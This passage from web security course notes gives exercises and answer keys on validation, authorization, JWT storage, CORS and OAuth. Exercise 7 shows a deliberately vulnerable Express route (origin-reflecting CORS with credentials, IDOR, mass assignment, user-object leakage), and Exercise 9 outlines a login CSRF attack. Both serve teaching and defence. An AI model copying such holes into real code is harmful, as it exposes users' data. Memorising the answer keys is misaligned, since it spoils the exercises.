> Fix: remove `password` completely (never put secrets in a JWT) and remove personal data the user shouldn't be showing around. Keep claims like `sub` and `exp`. `role` is fine to include if you accept that it stays stale until `exp` when an admin changes it (one of the session vs JWT trade-offs).

### Exercise 4 (Applied variation): Schema for creating a note

Write the input schema and route for `POST /api/notes`. The client may send a `body` (1 to 2000 characters, trimmed) and a `public` flag. The server must set `ownerId` from the logged-in user. Then explain what happens if Bob sends `{"body":"hi","ownerId":1}`. Also make sure the response doesn't leak the owner's user object.

> [!success]- Answer key
> ```js
> const newNoteSchema = z.strictObject({
>   body: z.string().trim().min(1).max(2000),
>   public: z.boolean(),
> });
>
> app.post('/api/notes', requireAuth, validateBody(newNoteSchema), (req, res) => {
>   const note = { id: nextId++, ...req.body, ownerId: req.user.id };
>   notes.push(note);
>   res.status(201).json(toPublicNote(note));
> });
> ```
>
> - The schema is an **allowlist**: only `body` and `public` are accepted.
> - `{"body":"hi","ownerId":1}` gets a **400**, because `z.strictObject` rejects unknown properties. With `z.object` it would be stripped instead. Either way Bob can't create a note in Alice's name.
> - `{ ...req.body, ownerId }` is listed on the slides as a mass assignment pattern. Here it's safe only because `req.body` has already been replaced by the parsed data. Putting `ownerId` **after** the spread also means the server's value wins.
> - `toPublicNote` is the output schema, so the response can't include the owner's full user object.

### Exercise 5 (Applied variation): Owner-only edits

The Notes API gets a new endpoint, `PATCH /api/notes/:id`. Anyone may **read** public notes, but only the owner may **edit** a note. A teammate reuses `canRead` for the edit check. Explain the bug and write the fix.

> [!success]- Answer key
> `canRead` returns true when `note.public` is true. Reusing it for edits means **any logged-in user can edit any public note**. That's broken object-level authorization (OWASP API1).
>
> Write a separate rule, in one function, and use it everywhere edits happen:
>
> ```js
> const canEdit = (user, note) => note.ownerId === user.id;
>
> app.patch('/api/notes/:id', requireAuth, validateBody(noteUpdateSchema), (req, res) => {
>   const note = notes.find(n => n.id === Number(req.params.id));
>   if (!note || !canRead(req.user, note)) {
>     return res.status(404).json({ error: 'Note not found' });
>   }
>   if (!canEdit(req.user, note)) {
>     return res.status(403).json({ error: 'Forbidden' });
>   }
>   Object.assign(note, req.body);
>   res.json(toPublicNote(note));
> });
> ```
>
> A user who can't even read the note gets 404, so the endpoint doesn't confirm it exists. A user who can see the public note already knows it exists, so 403 is reasonable there. Always returning 404 is also fine. `noteUpdateSchema` should be a strict, `.partial()` schema with only `body` and `public`, so the owner still can't change `ownerId`.

### Exercise 6 (Applied variation): Where should the token live?

Your SPA and API are served from the same origin. A teammate wants to store the JWT in `localStorage` and send it as a `Bearer` header "because then we don't have to worry about CSRF". Using the storage table and the XSS slide, explain what you would recommend and what risk remains either way.

> [!success]- Answer key
> They're right that a `Bearer` header in `localStorage` has no CSRF risk, because the browser doesn't attach it automatically. But page JavaScript can read `localStorage`, **and so can XSS**. One XSS bug (like Bob's `<img onerror>` note) sends the token to the attacker, who can then use it from anywhere until `exp`.
>
> The usual recommendation is an **`HttpOnly`, `SameSite`** cookie. JavaScript can't read it, so XSS can't steal it. Its CSRF risk is handled by `SameSite` (plus CSRF tokens or requiring JSON). Same origin also means no CORS setup is needed.
>
> What remains: **HttpOnly stops theft, not abuse.** If XSS runs in the page, it can still call the API as the user while the page is open. So you still need escaping (Lit/React defaults) and a CSP as further layers.

### Exercise 7 (Challenge): Find the flaws

This is the exercise from the end of the slides. Find at least **five** problems. For each, name the attack and the fix.

```js
app.use(cors({ origin: true, credentials: true }));

app.put('/api/orders/:id', requireAuth, (req, res) => {
  const order = orders.find(o => o.id === Number(req.params.id));
  Object.assign(order, req.body);
  res.json({ order, user: req.user });
});
```

> [!success]- Answer key
> 1. **CORS reflects any origin with credentials.** `origin: true` echoes back whatever `Origin` arrives, and `credentials: true` allows cookies. Any website the user visits can call this API as them and read the response (the "evil page" demo). **Fix:** an explicit allowlist, `cors({ origin: ['https://app.example.com'], credentials: true })`, or serve everything from one origin and drop CORS.
> 2. **No object-level authorization (IDOR / OWASP API1).** Any logged-in user can change any order by changing the id. **Fix:** a `canEdit(user, order)` rule such as `order.ownerId === user.id`, returning 404 when it fails.
> 3. **Mass assignment (OWASP API3).** `Object.assign(order, req.body)` copies every property, so the client can set `price`, `ownerId`, `status` and so on. **Fix:** `validateBody(orderUpdateSchema)` with a strict schema that only lists the fields a customer may change.
> 4. **Excessive data exposure (OWASP API3).** `user: req.user` sends the whole user object, including `salt` and `passwordHash`. The order might also contain internal fields. **Fix:** output schemas, e.g. `publicUser.parse(req.user)` and `publicOrder.parse(order)`, or just don't send the user.
> 5. **Missing "not found" handling, which leaks errors.** If the id doesn't exist, `order` is `undefined` and `Object.assign(undefined, ...)` throws a `TypeError`. Without a safe error handler, the default response can include a stack trace with paths and library versions (OWASP API8). **Fix:** `if (!order) return res.status(404)...`, plus the 4-parameter error handler that logs details and returns "Something went wrong".
>
> Other good answers: no **function-level** check if only certain roles should edit orders (`requireRole`), and no body **size limit** (`express.json({ limit: '10kb' })`).

### Exercise 8 (Challenge): Logout that doesn't log out

A team moves from sessions to JWTs. Access tokens last 7 days. Logout just deletes the token from `localStorage`. Bob's token is stolen through XSS, and Bob clicks "Log out" when he notices something is wrong.

1. Can the attacker still use the token? For how long?
2. Redesign the system using the refresh token approach from the slides. What does each part fix?
3. What is still not fixed?

> [!success]- Answer key
> 1. **Yes.** The server keeps no record of JWTs, so it can't forget one. Deleting Bob's copy in his browser doesn't affect the attacker's copy. It works until `exp`, so up to 7 days (the revocation problem).
> 2. Redesign:
>    - **Short-lived access token** (e.g. 15 minutes), sent as `Bearer`. A stolen one is only useful for minutes.
>    - **Refresh token** in an `HttpOnly` cookie, saved in a **server-side store**. Logout deletes it from the store, so no new access tokens can be issued.
>    - **Rotation**: each refresh replaces the refresh token. If an old one is used again, it was stolen, so revoke the whole chain.
>    - Better still, move the access token out of `localStorage` so XSS can't read it.
> 3. Not fixed: a stolen access token still works until its `exp` (15 minutes). Refresh tokens are **not an XSS fix**, because a payload running in the page can call `/api/refresh` itself. The store is also server state again, though it's only checked once per refresh. Given these costs, the slides point out that for one SPA and its own API, plain **sessions** are often simpler.

### Exercise 9 (Challenge): Skipping the `state` check

A developer implements "Log in with GitHub" but skips the `state` parameter because "the code is useless without our client secret anyway." Describe an attack that still works, and explain how `state` stops it.

> [!success]- Answer key
> The developer is right that an attacker can't use a stolen `code` without the client secret. But the attacker can use **their own** code. They start a GitHub login with their own account, stop before the callback, and send the victim a link to `/auth/github/callback?code=ATTACKERS_CODE`. The victim's browser visits it, our server exchanges the code (with our secret, which works fine), and the victim is now logged into **the attacker's** account. Anything the victim saves (notes, payment details) goes into an account the attacker controls. This is **login CSRF**.
>
> With `state`, our server puts a random value in **both** a cookie and the redirect URL when *this browser* starts the login. At the callback, it checks that the `state` in the URL matches the one in the cookie, and responds 400 if not. The victim never started a login, so their cookie doesn't hold the attacker's `state`, and the attack fails.

# External resources

- [MDN: Same-origin policy](https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy)
- [MDN: Cross-Origin Resource Sharing (CORS)](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS)
- [MDN: Using HTTP cookies (HttpOnly, Secure, SameSite)](https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies)
- [MDN: Content Security Policy (CSP)](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP)
- [MDN: HTTP 429 Too Many Requests](https://developer.mozilla.org/en-US/docs/Web/HTTP/Status/429)
- [OWASP API Security Top 10 (2023)](https://owasp.org/API-Security/editions/2023/en/0x11-t10/)
- [OWASP: Mass Assignment Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html)
- [jwt.io: Introduction to JSON Web Tokens](https://jwt.io/introduction)
- [jose library (panva/jose)](https://github.com/panva/jose)
- [Zod documentation](https://zod.dev)
- [OAuth.net: Authorization Code grant](https://oauth.net/2/grant-types/authorization-code/)
- [OAuth.net: PKCE](https://oauth.net/2/pkce/)
- [GitHub Docs: Authorizing OAuth apps](https://docs.github.com/en/apps/oauth-apps/building-oauth-apps/authorizing-oauth-apps)
- [Helmet](https://helmetjs.github.io/)
- [express-rate-limit on npm](https://www.npmjs.com/package/express-rate-limit)
- [cors package on npm](https://www.npmjs.com/package/cors)
- [Express: Error handling](https://expressjs.com/en/guide/error-handling.html)
- [DOMPurify](https://github.com/cure53/DOMPurify)
- [npm Docs: npm audit](https://docs.npmjs.com/cli/commands/npm-audit)

# Tags

#webdevelopment #backend #frontend #security #websecurity #apisecurity #cors #jwt #oauth #authorization #authentication #express #nodejs #javascript #zod #owasp #spa
